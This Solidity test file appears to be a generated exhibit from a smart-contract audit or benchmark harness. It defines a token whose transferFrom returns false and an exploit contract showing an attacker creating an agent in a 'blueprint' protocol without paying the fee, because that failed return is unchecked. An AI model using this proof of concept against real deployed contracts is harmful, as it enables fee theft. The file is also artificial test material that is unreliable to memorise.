// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L05_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (allowance[from][msg.sender] < amount) return false;
        if (balanceOf[from] < amount) return false;
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        if (balanceOf[msg.sender] < amount) return false;
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract Exploit_9015_L05_r3 is ExhibitHarness {
    uint256 private constant COST = 100e18;

    function exploit() internal override {
        FalseReturnToken_9015_L05_r3 token = new FalseReturnToken_9015_L05_r3();
        address attacker = address(0xA11CE);

        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), COST);

        // Dust balance, zero allowance: transferFrom returns false.
        token.mint(attacker, 1);

        bytes32 pid = keccak256("fresh-project");
        bool ok;
        bytes32 rid;

        vm.startPrank(attacker);
        try blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server", address(token)
        ) returns (bytes32 r) {
            ok = true;
            rid = r;
        } catch {
            ok = false;
        }
        vm.stopPrank();

        assertTrue(ok, "unchecked transferFrom should allow agent creation");
        assertTrue(rid != bytes32(0), "requestID not created");
        assertEq(token.balanceOf(blueprint.feeCollectionWalletAddress()), 0, "fee should not have been paid");
    }
}
